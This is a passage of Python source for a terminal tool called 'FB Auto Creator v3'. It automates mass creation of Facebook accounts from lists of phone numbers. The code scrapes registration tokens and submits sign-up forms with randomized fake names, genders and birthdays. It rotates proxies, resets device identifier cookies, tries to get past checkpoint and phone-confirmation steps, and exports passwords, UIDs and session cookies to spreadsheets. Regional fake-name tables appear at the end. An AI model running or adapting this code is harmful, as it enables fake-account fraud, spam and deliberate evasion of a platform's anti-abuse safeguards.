        "sec-fetch-site": "none", "sec-fetch-user": "?1",
        "Upgrade-Insecure-Requests": "1", "Cache-Control": "max-age=0"})
    px = (proxy or (cfg.get("proxy") or "")).strip()
    if px:
        s.proxies = {"http": px, "https": px}
    v_seed(s)
    if cfg.get("fresh_id", True):
        v_set_ck(s, "sb", _fresh_sb())
        v_set_ck(s, "datr", _rand_tok(12))
    if px:
        try:
            s.get("https://www.facebook.com/", timeout=15, allow_redirects=True)
        except Exception:
            s.proxies = {}
            dlog("proxy dead, direct fallback")
    return s


def v_ck(s):
    return ck_any(s)


def v_set_xref(s, qs, path="/mreg"):
    r = path + qs
    val = quote(json.dumps({"r": r, "h": r, "s": "m"}, separators=(",", ":")), safe="")
    v_set_ck(s, "x-referer", val)


def v_from_xref(s):
    try:
        raw = v_ck(s).get("x-referer", "")
        if not raw:
            return "", "", ""
        dec = unquote(raw)
        e = re.search(r"e_token=([A-Za-z0-9_\-]+)", dec)
        d = re.search(r"d_hash=([A-Fa-f0-9]+)", dec)
        c = re.search(r"cid=(\d+)", dec)
        return (e.group(1) if e else "", d.group(1) if d else "", c.group(1) if c else "")
    except Exception:
        return "", "", ""


V_HOSTS = (("https://mbasic.facebook.com/reg/", "https://mbasic.facebook.com/"),
           ("https://www.facebook.com/reg/", "https://www.facebook.com/"),
           ("https://m.facebook.com/reg/?cid=103&refid=8", "https://m.facebook.com/"))
H_HOSTS = (("https://www.facebook.com/reg/", "https://www.facebook.com/"),
           ("https://m.facebook.com/reg/?cid=103&refid=8", "https://m.facebook.com/"),
           ("https://mbasic.facebook.com/reg/", "https://mbasic.facebook.com/"))


def v_grab_tokens(html, url, xref):
    blob = (html or "") + "\n" + unquote(url or "") + "\n" + unquote(xref or "")
    e = d = c = ""
    m = TOK_RE.search(blob)
    if m:
        e = m.group(1)
    m = re.search(r"d_hash=([A-Fa-f0-9]{6,})", blob)
    if m:
        d = m.group(1)
    m = re.search(r"cid=(\d{1,6})", blob)
    if m:
        c = m.group(1)
    return e, d, c


def v_harvest(s, trace, cfg, hosts=None):
    try:
        s.get("https://mbasic.facebook.com/", timeout=cfg["timeout"], allow_redirects=True)
        trace.append("home ok")
    except Exception as e:
        trace.append("home net %s" % type(e).__name__)
    urls = list(hosts or V_HOSTS) + [("https://www.facebook.com/r.php?locale=en_US",
                                      "https://www.facebook.com/")]
    for url, ref in urls:
        host = url.split("//")[1].split("/")[0]
        try:
            r = s.get(url, timeout=cfg["timeout"], allow_redirects=True, headers={"Referer": ref})
        except Exception as e:
            trace.append("reg net %s" % type(e).__name__)
            continue
        html = r.text or ""
        trace.append("reg %s/%dB" % (r.status_code, len(html)))
        if not html:
            continue
        act, inputs, selects = v_read_form(html)
        lsd = v_tok(html, "lsd") or inputs.get("lsd", ("", ""))[1]
        if not lsd:
            trace.append("no lsd @%s" % host)
            continue
        dtsg = v_tok(html, "fb_dtsg")
        e2, d2, c2 = v_from_xref(s)
        etok = inputs.get("e_token", ("", ""))[1] or v_tok(html, "e_token") or e2
        dhash = inputs.get("d_hash", ("", ""))[1] or v_tok(html, "d_hash") or d2
        cid = inputs.get("cid", ("", ""))[1] or c2
        e3, d3, c3 = v_grab_tokens(html, r.url, v_ck(s).get("x-referer", ""))
        etok, dhash, cid = etok or e3, dhash or d3, cid or c3
        if not etok and act:
            m = TOK_RE.search(act)
            if m:
                etok = m.group(1)
        base = "https://" + host
        q = []
        if etok:
            q.append("e_token=" + etok)
        if dhash:
            q.append("d_hash=" + dhash)
        if cid:
            q.append("cid=" + cid)
        q += ["app_version=310", "tg=201", "cct=0", "src=0", "soft=hjk"]
        qs = "?" + "&".join(q)
        acts = []
        if act:
            acts.append(act if act.startswith("http") else base + act)
        acts += [base + "/reg/submit/" + qs, base + "/mreg/submit/" + qs]
        seen = []
        for a in acts:
            if a not in seen:
                seen.append(a)
        trace.append("tok e=%s d=%s" % ("y" if etok else "n", "y" if dhash else "n"))
        return {"inputs": inputs, "selects": selects, "actions": seen, "base": base,
                "lsd": lsd, "etok": etok, "dhash": dhash, "cid": cid, "dtsg": dtsg,
                "src": url, "qs": qs}
    return None


def v_build_payload(tk, p, phone, cc):
    data = {}
    for name, (typ, val) in tk["inputs"].items():
        if typ == "hidden" or name.lower() in ("lsd", "jazoest"):
            data[name] = val
    for name, opts in tk["selects"].items():
        n = name.lower()
        if "month" in n:
            want = str(p["bm"])
        elif "day" in n:
            want = str(p["bd"])
        elif "year" in n:
            want = str(p["by"])
        elif "country" in n:
            want = cc
        elif "sex" in n or "gender" in n:
            want = p["sex"]
        else:
            continue
        for v, t in opts:
            if v == want or t.strip().startswith(want):
                data[name] = v
                break
    data.update({"firstname": p["first"], "lastname": p["last"], "reg_email__": phone,
                 "reg_email_confirmation__": phone, "reg_passwd__": p["password"],
                 "sex": p["sex"], "birthday_month": str(p["bm"]),
                 "birthday_day": str(p["bd"]), "birthday_year": str(p["by"]),
                 "did_use_phone": "1", "__CONFIRM__": "1", "terms": "on",
                 "submit": "Sign Up", "lsd": tk["lsd"], "jazoest": v_jazoest(tk["lsd"]),
                 "app_version": "310", "tg": "201", "cct": "0", "src": "0",
                 "soft": "hjk", "_fb_noscript": "1", "ns": "1"})
    if tk["etok"]:
        data["e_token"] = tk["etok"]
    if tk["dhash"]:
        data["d_hash"] = tk["dhash"]
    if tk["cid"]:
        data["cid"] = tk["cid"]
    if tk.get("dtsg"):
        data["fb_dtsg"] = tk["dtsg"]
    for k in list(data):
        if "country" in k.lower():
            data[k] = cc
    data.pop("password", None)
    return data


def v_looks_done(s, text):
    if v_ck(s).get("c_user"):
        return True
    low = (text or "").lower()
    if any(x in low for x in CONFIRM_WORDS):
        return True
    return any(p in low for p, _ in ERR_WORDS)


def v_try_skip(s, html, base, cfg):
    for m in re.finditer(r'<a[^>]+href="([^"]+)"[^>]*>(.*?)</a>', html or "", re.S | re.I):
        url = m.group(1).replace("&amp;", "&")
        txt = re.sub(r"<[^>]+>", " ", m.group(2)).strip().lower()
        if not any(h in txt for h in SKIP_HINTS):
            continue
        u = url if url.startswith("http") else base + url
        try:
            r = s.get(u, timeout=cfg["timeout"], allow_redirects=True)
        except Exception:
            continue
        if v_ck(s).get("c_user"):
            return True, r
    return False, None


def v_login_uid(phone, pw, cfg, cookies):
    s = v_new_session(cfg)
    for k, v in (cookies or {}).items():
        v_set_ck(s, k, v)
    try:
        r = s.get("https://m.facebook.com/login/", timeout=cfg["timeout"], allow_redirects=True)
    except Exception:
        return "", {}
    html = r.text or ""
    lsd = v_tok(html, "lsd")
    act, inputs, _ = v_read_form(html)
    data = {"email": phone, "pass": pw, "login": "Log In"}
    if lsd:
        data.update({"lsd": lsd, "jazoest": v_jazoest(lsd)})
    for k, (t, v) in inputs.items():
        if t == "hidden":
            data.setdefault(k, v)
    if not act:
        act = "/login/device-based/regular/login/"
    url = act if act.startswith("http") else "https://m.facebook.com" + act
    try:
        s.post(url, data=data, timeout=cfg["timeout"], allow_redirects=True,
               headers={"Referer": "https://m.facebook.com/login/",
                        "Origin": "https://m.facebook.com",
                        "Content-Type": "application/x-www-form-urlencoded"})
    except Exception:
        pass
    c = v_ck(s)
    if c.get("c_user"):
        return c["c_user"], c
    try:
        r2 = s.get("https://mbasic.facebook.com/profile.php", timeout=cfg["timeout"],
                   allow_redirects=True)
        m = re.search(r"[?&]id=(\d{6,})", r2.url or "")
        if m:
            return m.group(1), v_ck(s)
    except Exception:
        pass
    return "", c


def v_login_retry(ident, pw, cfg, cookies=None):
    for _ in range(3):
        uid, c = v_login_uid(ident, pw, cfg, cookies or {})
        if uid:
            return uid, c
        time.sleep(2.0)
    return "", {}


def v_mbasic_retry(p, cfg, trace):
    try:
        s = v_new_session(cfg)
        r = s.get("https://mbasic.facebook.com/reg/", timeout=cfg["timeout"], allow_redirects=True)
        act, inputs, selects = v_read_form(r.text)
        lsd = v_tok(r.text, "lsd") or inputs.get("lsd", ("", ""))[1]
        if not lsd:
            return None
        tk = {"inputs": inputs, "selects": selects, "lsd": lsd, "etok": "", "dhash": "",
              "cid": "", "dtsg": v_tok(r.text, "fb_dtsg"), "qs": "",
              "base": "https://mbasic.facebook.com"}
        data = v_build_payload(tk, p, re.sub(r"\D", "", p["phone"]), cfg["cc"])
        url = urljoin("https://mbasic.facebook.com", act or "/reg/submit/")
        pr = s.post(url, data=data, timeout=cfg["timeout"] + 10, allow_redirects=True,
                    headers={"Referer": "https://mbasic.facebook.com/reg/",
                             "Origin": "https://mbasic.facebook.com",
                             "Content-Type": "application/x-www-form-urlencoded"})
        trace.append("mbasic retry %s" % pr.status_code)
        if v_ck(s).get("c_user"):
            return {"uid": v_ck(s)["c_user"], "cookies": v_ck(s)}
        if is_checkpoint(pr.url, pr.text):
            cu = resolve_checkpoint(s, pr.url, pr.text, cfg, trace)
            if cu:
                return {"uid": cu, "cookies": v_ck(s)}
        uid, lc = v_login_retry(p["phone"], p["password"], cfg, v_ck(s))
        if uid:
            return {"uid": uid, "cookies": lc}
    except Exception as e:
        trace.append("mbasic retry err %s" % type(e).__name__)
    return None


def v_one_attempt(p, cfg, trace, fmt, proxy):
    s = v_new_session(cfg, proxy)
    tk = v_harvest(s, trace, cfg)
    if not tk:
        raise RuntimeError("no token | " + " , ".join(trace[-3:]))
    phone = re.sub(r"\D", "", fmt)
    data = v_build_payload(tk, p, phone, cfg["cc"])
    v_set_xref(s, tk["qs"])
    pr, best = None, None
    for act in tk["actions"]:
        try:
            time.sleep(random.uniform(0.5, 1.4))
            pr = s.post(act, data=data, timeout=cfg["timeout"] + 10, allow_redirects=True,
                        headers={"Referer": tk["base"] + "/reg/" + tk["qs"],
                                 "Origin": tk["base"],
                                 "Content-Type": "application/x-www-form-urlencoded"})
            trace.append("post %s -> %s" % (act.split("facebook.com")[-1][:18], pr.status_code))
            if pr.status_code < 400 and len(pr.text or "") > 800:
                best = pr
                if v_looks_done(s, pr.text):
                    break
        except Exception as e:
            trace.append("post err %s" % type(e).__name__)
    pr = best or pr
    if pr is None:
        raise RuntimeError("all submit paths failed")
    body = pr.text or ""
    low = body.lower()
    if v_ck(s).get("c_user"):
        return {"status": "OK", "uid": v_ck(s)["c_user"], "cookies": v_ck(s), "fmt": fmt,
                "confirmed": True}
    a2, f2, _ = v_read_form(body)
    is_confirm = any(x in low for x in CONFIRM_WORDS)
    if is_checkpoint(pr.url, body):
        trace.append("checkpoint hit")
        purl, fresh = cp_refresh(s, pr.url, cfg, body)
        cu = resolve_checkpoint(s, purl, fresh, cfg, trace)
        if cu:
            return {"status": "OK", "uid": cu, "cookies": v_ck(s), "fmt": fmt, "confirmed": True}
        rt = v_mbasic_retry(p, cfg, trace)
        if rt:
            return {"status": "OK", "uid": rt["uid"], "cookies": rt["cookies"], "fmt": fmt,
                    "confirmed": True}
        uid2, lc2 = v_login_retry(phone, p["password"], cfg, v_ck(s))
        if uid2:
            return {"status": "OK", "uid": uid2, "cookies": lc2 or v_ck(s), "fmt": fmt,
                    "confirmed": False}
        return {"status": "CHECKPOINT", "uid": "", "cookies": v_ck(s), "action": a2,
                "fields": {k: v[1] for k, v in f2.items()}, "confirm_url": pr.url,
                "fmt": fmt, "confirmed": False, "err": "checkpoint unsolved - queue"}
    if is_confirm and cfg.get("skip_probe", True):
        ok, _ = v_try_skip(s, body, tk["base"], cfg)
        if ok:
            return {"status": "OK", "uid": v_ck(s).get("c_user", ""), "cookies": v_ck(s),
                    "fmt": fmt, "confirmed": True}
    uid, lc = v_login_uid(phone, p["password"], cfg, v_ck(s))
    if uid:
        return {"status": "OK", "uid": uid, "cookies": lc or v_ck(s), "fmt": fmt,
                "confirmed": not is_confirm}
    if is_confirm:
        item = {"cookies": v_ck(s), "action": a2, "fields": {k: v[1] for k, v in f2.items()},
                "confirm_url": pr.url}
        w()
        w(B + MAG + "  confirmation code needed for +%s" % phone + R)
        for _ in range(2):
            code = ask_code("code", 3)
            if not code:
                break
            res = v_do_confirm(item, code, cfg)
            if res["status"] == "OK":
                return {"status": "OK", "uid": res["uid"], "cookies": res["cookies"],
                        "fmt": fmt, "confirmed": True}
            if res["status"] in ("WRONG", "RETRY"):
                continue
            break
        return {"status": "CONFIRM", "uid": "", "cookies": v_ck(s), "action": a2,
                "fields": {k: v[1] for k, v in f2.items()}, "confirm_url": pr.url,
                "fmt": fmt, "confirmed": False}
    for phrase, st in ERR_WORDS:
        if phrase in low:
            return {"status": st, "uid": "", "cookies": v_ck(s), "err": phrase, "fmt": fmt}
    if "reg_email__" in body:
        raw = re.findall(r'class="[^"]*(?:error|_5s6c|mfsm)[^"]*"[^>]*>(.*?)<', body, re.S)
        msg = " | ".join(re.sub(r"<[^>]+>", " ", x).strip() for x in raw)[:140]
        return {"status": "FAIL", "uid": "", "cookies": v_ck(s),
                "err": "re-render: " + (msg or "no msg"), "fmt": fmt}
    dump_page(body)
    return {"status": "FAIL", "uid": "", "cookies": v_ck(s), "err": "unknown %s" % pr.status_code,
            "fmt": fmt}


def v_create_account(phone, pw, cfg, proxies):
    if random.random() < 0.5:
        first, sex = random.choice(FIRST_F), "1"
    else:
        first, sex = random.choice(FIRST_M), "2"
    p = {"phone": phone, "password": pw, "first": first, "last": random.choice(LAST_N),
         "sex": sex, "by": random.randint(1988, 2005), "bm": random.randint(1, 12),
         "bd": random.randint(1, 28)}
    name = "%s %s" % (first, p["last"])
    country = CC_NAME.get(cfg["cc"], "Country +%s" % cfg["cc"])
    dev = random.choice(DEV_POOL)
    fmts = v_variants(phone, cfg["cc"])
    pool = list(proxies)
    random.shuffle(pool)
    trace, err = [], ""
    tries = max(2, int(cfg.get("retries", 6)))

    def finish(r):
        r.update({"name": name, "pass": pw, "phone": phone, "gender": sex,
                  "dob": (p["bd"], p["bm"], p["by"]), "dev": dev, "country": country})
        return r

    for i in range(tries):
        fmt = fmts[min(i // 2, len(fmts) - 1)]
        px = pool[i % len(pool)] if pool else None
        try:
            r = v_one_attempt(p, cfg, trace, fmt, px)
            if r["status"] == "OK":
                if not r.get("uid"):
                    r["uid"] = v_resolve_uid(r.get("cookies", {}), cfg)
                return finish(r)
            if r["status"] in ("USED", "LIMIT", "CONFIRM", "CHECKPOINT"):
                return finish(r)
            if r["status"] == "BADNUM":
                err = "invalid format (%s)" % fmt
                continue
            return finish(r)
        except Exception as e:
            err = "%s: %s" % (type(e).__name__, str(e)[:60])
            dlog("try %d %s -> %s" % (i + 1, phone, err))
            time.sleep(random.uniform(1.0, 2.2))
    return finish({"status": "FAIL", "uid": "", "cookies": {}, "err": err or "unknown"})


def v_resolve_uid(c, cfg):
    if (c or {}).get("c_user"):
        return c["c_user"]
    uid, _ = v_login_uid("", "", cfg, c)
    return uid


def v_do_confirm(item, code, cfg):
    s = v_new_session(cfg)
    for k, v in (item.get("cookies") or {}).items():
        v_set_ck(s, k, v)
    act, flds = item.get("action") or "", dict(item.get("fields") or {})
    if not act:
        try:
            r = s.get(item.get("confirm_url") or "https://m.facebook.com/confirmphone.php",
                      timeout=cfg["timeout"], allow_redirects=True)
        except Exception as e:
            return {"status": "FAIL", "err": type(e).__name__}
        act, f2, _ = v_read_form(r.text or "")
        flds = {k: v[1] for k, v in f2.items()}
    if not act:
        return {"status": "FAIL", "err": "no confirm form"}
    m = re.match(r"(https?://[^/]+)", act)
    base = m.group(1) if m else "https://m.facebook.com"
    if act.startswith("/"):
        act = base + act
    fld = next((k for k in ("code", "sms_code", "pin", "approvals_code") if k in flds), "code")
    flds[fld] = code
    try:
        r = s.post(act, data=flds, timeout=cfg["timeout"] + 5, allow_redirects=True,
                   headers={"Referer": item.get("confirm_url") or act, "Origin": base,
                            "Content-Type": "application/x-www-form-urlencoded"})
    except Exception as e:
        return {"status": "FAIL", "err": type(e).__name__}
    c = v_ck(s)
    low = (r.text or "").lower()
    if c.get("c_user"):
        return {"status": "OK", "uid": c["c_user"], "cookies": c}
    if "incorrect" in low or "wrong" in low:
        return {"status": "WRONG"}
    if is_checkpoint(r.url, r.text):
        cu = resolve_checkpoint(s, r.url, r.text, cfg, [])
        if cu:
            return {"status": "OK", "uid": cu, "cookies": v_ck(s)}
        item["cookies"] = c
        item["confirm_url"] = r.url
        return {"status": "RETRY"}
    a2, f2, _ = v_read_form(r.text or "")
    if a2 and "confirm" in a2.lower():
        item["action"] = a2
        item["fields"] = {k: v[1] for k, v in f2.items()}
        item["cookies"] = c
        item["confirm_url"] = r.url
        return {"status": "RETRY"}
    return {"status": "FAIL", "err": "confirm rejected"}


def v_load_pending():
    try:
        with open(PENDING) as f:
            return json.load(f)
    except Exception:
        return []


def v_save_pending(x):
    try:
        with open(PENDING, "w") as f:
            json.dump(x, f, indent=1)
    except Exception:
        pass


def v_push_pending(i):
    x = v_load_pending()
    if any(p.get("phone") == i.get("phone") for p in x):
        return
    x.append(i)
    v_save_pending(x)


def v_mark_done(num):
    try:
        with open(DONE_FILE, "a") as f:
            f.write(num + "\n")
    except Exception:
        pass


def v_banner():
    global WIDTH, CW
    WIDTH = _tw()
    CW = min(WIDTH, 44)
    clr()
    for ln, c in zip(BANNER, BGRAD):
        w(B + c + ln + R)
    w()
    w(B + MAG + "      T  O  O  L" + R + DEEP + "  |  FB Auto Creator v3" + R)
    rule("=", WIDTH + 2, CYAN)
    w(DEEP + "  engine: " + R + YLW + ("lite mreg" + (" + cffi" if HAVE_CFFI else " + requests")) +
      R + DEEP + " . " + R + GR + "v3" + R + DEEP + ("  [termux]" if IS_TERMUX else "") + R)
    rule("=", WIDTH + 2, CYAN)
    w()


def v_menu(cfg):
    v_banner()
    items = [("1", GR, "Start creator (no OTP)"), ("2", YLW, "Confirm queue (%d)" % len(v_load_pending())),
             ("3", CYAN, "Change password"), ("4", CYAN, "View password"),
             ("5", CYAN, "Settings"), ("6", CYAN, "Load numbers (/sdcard)"),
             ("7", CYAN, "Diagnose"), ("8", CYAN, "Export accounts (csv)"),
             ("9", CYAN, "Export login sheet"), ("d", CYAN, "Deps / Termux check"),
             ("0", RD, "Exit")]
    _edge("+", "-", "+", DEEP)
    _hrow("MAIN MENU", DEEP)
    _edge("+", "-", "+", DEEP)
    for k, col, label in items:
        line = " [%s]  %s" % (k, label)
        w(B + DEEP + " |" + R + B + col + line + R + " " * max(1, CW - len(line)) + B + DEEP + "|" + R)
    _edge("+", "-", "+", DEEP)
    w(DEEP + "  pass: " + R + PALE + v_mask(cfg["password"]) + R)
    w()
    try:
        return input(MAG + "  > Choose : " + R).strip().lower()
    except EOFError:
        return "0"


def v_change_password(cfg):
    v_banner()
    w(B + CYAN + "  NEW PASSWORD" + R); rule()
    while True:
        a = input(DEEP + "  Password : " + R).strip()
        if len(a) < 6:
            w(RD + "  min 6 chars." + R); continue
        b = input(DEEP + "  Confirm  : " + R).strip()
        if a != b:
            w(RD + "  mismatch." + R); continue
        cfg["password"] = a
        v_save_cfg(cfg)
        w(); w(GR + "  saved -> " + R + YLW + v_mask(a) + R)
        pause(); return


def v_settings(cfg):
    v_banner()
    w(B + CYAN + "  SETTINGS" + R); rule()
    w(DEEP + "  cc %s  proxy %s  delay %s  batch %s  retries %s  skip %s" %
      (cfg["cc"], cfg["proxy"] or "none", cfg["delay"], cfg["batch"], cfg["retries"],
       cfg["skip_probe"]) + R)
    w()
    cc = re.sub(r"\D", "", input(DEEP + "  cc [Enter=keep] : " + R).strip())
    if cc:
        cfg["cc"] = cc
    px = input(DEEP + "  default proxy [Enter=keep, - = clear] : " + R).strip()
    if px == "-":
        cfg["proxy"] = ""
    elif px:
        cfg["proxy"] = px
    dl = input(DEEP + "  delay [Enter=keep] : " + R).strip()
    if dl.isdigit():
        cfg["delay"] = int(dl)
    bt = input(DEEP + "  batch [Enter=keep, 0=off] : " + R).strip()
    if bt.isdigit():
        cfg["batch"] = int(bt)
    rt = input(DEEP + "  retries [Enter=keep] : " + R).strip()
    if rt.isdigit():
        cfg["retries"] = max(2, int(rt))
    sk = input(DEEP + "  skip probe on/off : " + R).strip().lower()
    if sk in ("on", "off"):
        cfg["skip_probe"] = sk == "on"
    fi = input(DEEP + "  fresh id on/off : " + R).strip().lower()
    if fi in ("on", "off"):
        cfg["fresh_id"] = fi == "on"
    v_save_cfg(cfg)
    w(GR + "  saved." + R); pause()


def v_deps_check(cfg):
    v_banner()
    w(B + CYAN + "  DEPS" + R); rule()
    w(DEEP + "  python: " + R + YLW + sys.version.split()[0] + R)
    w(DEEP + "  curl_cffi: " + R + (GR + "ok" + R if HAVE_CFFI else RD + "missing" + R))
    if not HAVE_CFFI:
        w(); w(YLW + "  works without cffi." + R)
        w("    pkg install -y python clang libcurl openssl" + R)
        w("    pip install -U requests curl_cffi" + R)
    pause()


def v_diagnose(cfg):
    v_banner()
    w(B + CYAN + "  DIAGNOSE" + R); rule()
    tr = []
    s = v_new_session(cfg)
    tk = v_harvest(s, tr, cfg)
    for l in tr:
        w("  " + (GR if ("200" in l or "ok" in l or "e=y" in l) else DEEP) + l + R)
    w()
    w((GR + "  TOKEN OK  src=" + tk["src"] if tk else RD + "  no token") + R)
    pause()


def v_export_csv():
    v_banner()
    w(B + CYAN + "  EXPORT CSV" + R); rule()
    if not os.path.exists(ACCOUNTS):
        w(RD + "  nothing yet." + R); pause(); return
    rows = []
    with open(ACCOUNTS, encoding="utf-8") as f:
        txt = f.read()
    for blk in txt.split("=====")[1:]:
        g = lambda k: (re.search(k + r"\s*:\s*(.*)", blk) or [None, ""])[1].strip()
        rows.append([g("NUMBER"), g("UID"), g("PASSWORD"), g("STATUS"), g("COOKIE")])
    p = out_path("rakib_export.csv")
    with open(p, "w", newline="", encoding="utf-8") as f:
        cw = csv.writer(f)
        cw.writerow(["number", "uid", "password", "status", "cookie"])
        cw.writerows(rows)
    w(GR + "  %d rows -> %s" % (len(rows), p) + R); pause()


def v_export_sheet():
    v_banner()
    w(B + CYAN + "  LOGIN SHEET" + R); rule()
    if not os.path.exists(ACCOUNTS_J):
        w(RD + "  no jsonl yet." + R); pause(); return
    out = []
    with open(ACCOUNTS_J, encoding="utf-8") as f:
        for l in f:
            try:
                d = json.loads(l)
            except Exception:
                continue
            if d.get("uid"):
                out.append([d["number"], d["uid"], d["password"], d.get("name", "")])
    p = out_path("rakib_login_sheet.csv")
    with open(p, "w", newline="", encoding="utf-8") as f:
        cw = csv.writer(f)
        cw.writerow(["number", "uid", "password", "name"])
        cw.writerows(out)
    w(GR + "  %d rows -> %s" % (len(out), p) + R); pause()


def v_collect_numbers(cfg, preset=None):
    if preset:
        return preset
    v_banner()
    w(B + CYAN + "  NUMBER INPUT" + R); rule()
    w(DEEP + "  one per line, empty line = start   'f' = /sdcard file" + R); w()
    nums = []
    while True:
        try:
            raw = input(YLW + "  Number #%d : " % (len(nums) + 1) + R).strip()
        except EOFError:
            break
        if not raw:
            if nums:
                break
            continue
        if raw.lower() == "f":
            for n in v_load_file_numbers(cfg):
                if n not in nums:
                    nums.append(n)
            continue
        n = v_norm_number(raw, cfg["cc"])
        if not n or n in nums:
            w(RD + "  bad/dup skipped." + R); continue
        nums.append(n)
        w(GR + "  + #%d -> +%s" % (len(nums), n) + R)
    return nums


def v_load_file_numbers(cfg, quiet=False):
    if not quiet:
        v_banner()
        w(B + CYAN + "  LOAD FROM FILE" + R); rule()
    p = input(DEEP + "  path : " + R).strip().strip("'\"")
    if not p or not os.path.exists(p):
        w(RD + "  not found." + R)
        if not quiet:
            pause()
        return []
    nums = []
    with open(p, errors="ignore") as f:
        for l in f:
            n = v_norm_number(l, cfg["cc"])
            if n and n not in nums:
                nums.append(n)
    w(GR + "  loaded %d." % len(nums) + R)
    if not quiet:
        pause()
    return nums


def v_run(cfg, preset=None):
    if not cfg["password"]:
        v_banner(); w(RD + "  set password first [3]." + R); pause(); return
    nums = v_collect_numbers(cfg, preset)
    if not nums:
        return
    proxies = v_load_proxies()
    v_banner()
    w(B + GR + "  ENGINE STARTED" + R); rule()
    w(DEEP + "  queue: " + R + CYAN + str(len(nums)) + R + DEEP + "  cc: " + R + YLW + cfg["cc"] + R)
    w()
    ok = cf = fail = 0
    for i, num in enumerate(nums, 1):
        hud(ok, cf, fail)
        w()
        sp = Spin("creating account"); sp.start()
        try:
            r = v_create_account(num, cfg["password"], cfg, proxies)
        except KeyboardInterrupt:
            sp.stop(); w(YLW + "\n  interrupted." + R); break
        except Exception as e:
            r = {"status": "FAIL", "name": "-", "pass": cfg["password"], "phone": num,
                 "uid": "", "cookies": {}, "err": type(e).__name__, "gender": "1",
                 "dob": (1, 1, 2000), "dev": "-", "country": "-"}
        sp.stop()
        acc_view(i, r)
        v_mark_done(num)
        if r["status"] == "OK":
            ok += 1
        elif r["status"] in ("CONFIRM", "CHECKPOINT"):
            cf += 1; v_push_pending(r)
        else:
            fail += 1
        w()
        if i < len(nums):
            d = int(cfg.get("delay", 45))
            b = int(cfg.get("batch", 5) or 0)
            if b and i % b == 0:
                d *= 4
                w(YLW + "  batch break %ds - toggle mobile data" % d + R)
            else:
                w(DEEP + "  %ds delay..." % d + R)
            time.sleep(d)
            w()
    hud(ok, cf, fail)
    pause()


def v_confirm_queue(cfg):
    items = v_load_pending()
    v_banner()
    w(B + CYAN + "  CONFIRM QUEUE" + R); rule()
    if not items:
        w(DEEP + "  empty." + R); pause(); return
    left, done = [], 0
    for idx, it in enumerate(items, 1):
        w(DEEP + "  -- [%d/%d] %s" % (idx, len(items), it["phone"]) + R)
        while True:
            try:
                code = input(YLW + "     code > " + R).strip()
            except EOFError:
                left.extend(items[idx - 1:]); break
            if code.lower() == "q":
                left.extend(items[idx - 1:]); break
            if code == "0":
                left.append(it); break
            if not code.isdigit():
                w(RD + "     digits only." + R); continue
            sp = Spin("confirming"); sp.start()
            res = v_do_confirm(it, code, cfg)
            sp.stop()
            if res["status"] == "OK":
                it["uid"] = res.get("uid") or v_resolve_uid(res.get("cookies", {}), cfg)
                it["cookies"] = res.get("cookies", {})
                store_any(it, "OK"); save_ok(it)
                w(GR + "     VERIFIED  UID: %s" % (it["uid"] or "-") + R)
                done += 1
                break
            if res["status"] == "WRONG":
                w(RD + "     wrong code" + R); continue
            if res["status"] == "RETRY":
                w(YLW + "     next step" + R); continue
            w(RD + "     %s" % res.get("err", "-") + R)
            left.append(it); break
        w()
    v_save_pending(left)
    rule()
    w(B + "  verified: " + R + GR + str(done) + R + DEEP + "  left: " + R + YLW + str(len(left)) + R)
    rule(); pause()


def tool_v3():
    cfg = v_load_cfg()
    v_base_cookies()
    while True:
        ch = v_menu(cfg)
        if ch == "1":
            v_run(cfg)
        elif ch == "2":
            v_confirm_queue(cfg)
        elif ch == "3":
            v_change_password(cfg)
        elif ch == "4":
            v_banner(); w(B + CYAN + "  SAVED PASSWORD" + R); rule()
            w("  " + YLW + (cfg["password"] or "(empty)") + R); pause()
        elif ch == "5":
            v_settings(cfg)
        elif ch == "6":
            n = v_load_file_numbers(cfg)
            if n:
                v_run(cfg, n)
        elif ch == "7":
            v_diagnose(cfg)
        elif ch == "8":
            v_export_csv()
        elif ch == "9":
            v_export_sheet()
        elif ch == "d":
            v_deps_check(cfg)
        elif ch == "0":
            return


# ============================ geo creator ============================
CONFIG_FILE = os.path.join(BASE, "rakib_config.json")
FALLBACK_CC = "880"
REGION = {
    "eu": (["Lukas", "Marco", "Andrei", "Tomas", "Pavel", "Milan", "Erik", "Nikola"],
           ["Anna", "Elena", "Sofia", "Maja", "Clara", "Petra", "Ines", "Nina"],
           ["Novak", "Horvat", "Kovac", "Petrov", "Nowak", "Nagy", "Popescu", "Sokolov"]),
    "af": (["Kwame", "Chidi", "Sipho", "Amani", "Tunde", "Kofi", "Juma", "Musa"],
           ["Amara", "Ngozi", "Thandi", "Aisha", "Zola", "Fatou", "Nia", "Lerato"],
           ["Mensah", "Okafor", "Dlamini", "Diallo", "Kamau", "Banda", "Traore", "Owusu"]),
    "latam": (["Mateo", "Diego", "Lucas", "Andres", "Javier", "Rafael", "Camilo", "Bruno"],
              ["Valentina", "Camila", "Isabella", "Lucia", "Sofia", "Daniela", "Mariana", "Paula"],
              ["Garcia", "Rodriguez", "Lopez", "Martinez", "Silva", "Torres", "Ramirez", "Flores"]),
    "asia": (["Wei", "Haruto", "Minh", "Arif", "Kiran", "Bayu", "Somchai", "Jae"],
             ["Mei", "Yui", "Linh", "Siti", "Anita", "Putri", "Mai", "Jiwoo"],
             ["Wang", "Sato", "Nguyen", "Rahman", "Sharma", "Wijaya", "Chai", "Kim"]),
    "me": (["Omar", "Ali", "Yousef", "Karim", "Tariq", "Faisal", "Hamza", "Sami"],
           ["Fatima", "Noor", "Layla", "Aisha", "Mariam", "Salma", "Dana", "Hana"],
           ["Hassan", "Khalil", "Nasser", "Saleh", "Rahman", "Aziz", "Mansour", "Farah"])}
CC_REGION = {"20": "af", "27": "af", "51": "latam", "56": "latam", "58": "latam", "60": "asia",
             "62": "asia", "66": "asia", "84": "asia", "86": "asia", "961": "me", "962": "me",
             "971": "me", "966": "me", "974": "me"}
COUNTRY = {
    "880": ("Bangladesh", FIRST_M, FIRST_F, LAST_N,
            [("Redmi Note 11", "12"), ("SM-A135F", "12")]),
    "91": ("India", ["Rahul", "Arjun", "Rohit", "Vikram", "Aditya", "Suresh", "Karan", "Amit"],
           ["Priya", "Neha", "Pooja", "Anjali", "Kavya", "Divya", "Shreya", "Meera"],
           ["Sharma", "Verma", "Patel", "Reddy", "Nair", "Iyer", "Gupta", "Singh"],
           [("SM-M135F", "13"), ("Redmi Note 12", "13")]),
    "92": ("Pakistan", ["Bilal", "Usman", "Hamza", "Faisal", "Zeeshan", "Kamran", "Salman", "Imran"],
           ["Ayesha", "Fatima", "Sana", "Hira", "Maria", "Rabia", "Sadia", "Zara"],
           ["Khan", "Malik", "Butt", "Raja", "Qureshi", "Awan", "Chaudhry", "Mirza"],
